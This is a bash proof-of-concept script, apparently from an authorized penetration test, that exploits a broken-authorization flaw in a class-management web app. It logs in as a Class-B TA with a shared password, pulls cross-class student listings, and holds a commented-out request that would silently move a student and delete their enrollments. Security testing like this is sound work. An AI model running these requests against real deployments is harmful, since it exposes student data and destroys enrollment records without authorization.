#!/usr/bin/env bash
# Attack 7 - category E (authorization, read from the target's source):
# a Class-B TA can move a Class-A student into Class B, silently deleting the
# student's Class-A enrollment. This removes the student from Class A's roster and
# gradebook without the Class-A TA or an admin approving anything.
#
# Target: leetkob-awad-26 live deployment. ta_b = Class B (id 2), student_1 = Class A (id 4).
# Sent:   2026-12-08 07:52:55Z - 07:55:50Z, one request per second.
#
# Code path (live deployment, matches target `main` @ 7a569df):
#   src/backend/features/classes/classes-controller.js:236-268  checks only
#     `isStaff(req.user, classId)` for the class in the URL, never the student's class.
#   src/backend/features/classes/classes-model.js:134-151      checks only that the user
#     is a student, then qDeleteUserAllEnrollments + qUpdateUserClass(classId, studentId).
#
# WARNING: the last request is the destructive step and was NOT executed during the test
# (it would move a real student). It is listed so the grader can replay it on a copy of
# the deployment. Everything above it is the read-only precondition and was executed.
set -euo pipefail
BASE=${BASE:-https://leetkob-awad-26-kr.koreacentral.cloudapp.azure.com}

tok() {
  curl -sS -X POST "$BASE/api/login" -H 'content-type: application/json' \
    -d "{\"username\":\"$1\",\"password\":\"password123\"}" \
    | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])'
}

TA_B=$(tok ta_b); sleep 1

# Precondition (executed 07:52:55Z): the global directory returns Class-A students
# to a Class-B TA - ids 6, 7, 4, 5 - although /api/classes/1/students is 403 for the
# same caller (07:52:58Z).
curl -sS -i "$BASE/api/students" -H "Authorization: Bearer $TA_B"; sleep 1
curl -sS -i "$BASE/api/classes/2/students" -H "Authorization: Bearer $TA_B"; sleep 1
curl -sS -i "$BASE/api/classes/1/students" -H "Authorization: Bearer $TA_B"

# Destructive step - NOT executed. Expected on this code path: 200 and student_1
# (class_id 1) is re-pointed at class 2, with all class-1 enrollments deleted.
# curl -sS -i -X POST "$BASE/api/classes/2/students" \
#   -H "Authorization: Bearer $TA_B" -H 'content-type: application/json' \
#   -d '{"studentId":4}'
